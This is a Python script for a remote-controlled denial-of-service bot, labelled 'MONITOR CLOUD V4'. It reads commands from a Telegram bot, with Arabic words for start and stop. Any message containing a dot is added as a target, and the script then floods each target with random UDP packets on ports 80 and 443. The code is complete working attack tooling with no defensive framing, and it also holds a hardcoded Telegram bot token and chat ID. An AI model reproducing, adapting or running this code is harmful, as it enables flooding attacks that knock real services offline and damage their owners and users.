import socket, random, threading, time, requests

TOKEN = "8618413704:AAFH_2sGNrebstjFPIm5TdnDQfpDdGp8I8c"
ID = "8343706519"
TARGETS = []
STATUS = "STOPPED"

def telegram(msg):
    try: requests.post(f"https://api.telegram.org/bot{TOKEN}/sendMessage", json={"chat_id": ID, "text": msg})
    except: pass

def cloud_sniper():
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    while True:
        if STATUS == "RUNNING" and TARGETS:
            try:
                for ip in TARGETS:
                    payload = random._urandom(1024)
                    sock.sendto(payload, (ip, 80))
                    sock.sendto(payload, (ip, 443))
                time.sleep(0.01)
            except: pass
        else: time.sleep(1)

def cloud_controller():
    global STATUS, TARGETS
    last_id = 0
    while True:
        try:
            url = f"https://api.telegram.org/bot{TOKEN}/getUpdates?offset={last_id + 1}"
            res = requests.get(url).json()
            for up in res.get("result", []):
                last_id = up["update_id"]
                msg = up.get("message", {}).get("text", "").strip()

                if msg == "/start":
                    help_text = "🛰️ MONITOR CLOUD V4 ONLINE\n---\n• Send IP directly\n• Send 'اشتغل' to start\n• Send 'توقف' to stop"
                    telegram(help_text)
                elif msg == "اشتغل":
                    if not TARGETS: telegram("⚠️ No targets!")
                    else:
                        STATUS = "RUNNING"
                        telegram("🚀 Running...")
                elif msg == "توقف":
                    STATUS = "STOPPED"
                    telegram("🛑 Stopped.")
                elif "." in msg:
                    TARGETS.append(msg)
                    telegram(f"✅ Added: {msg}")
        except: pass
        time.sleep(1)

threading.Thread(target=cloud_sniper, daemon=True).start()
cloud_controller()
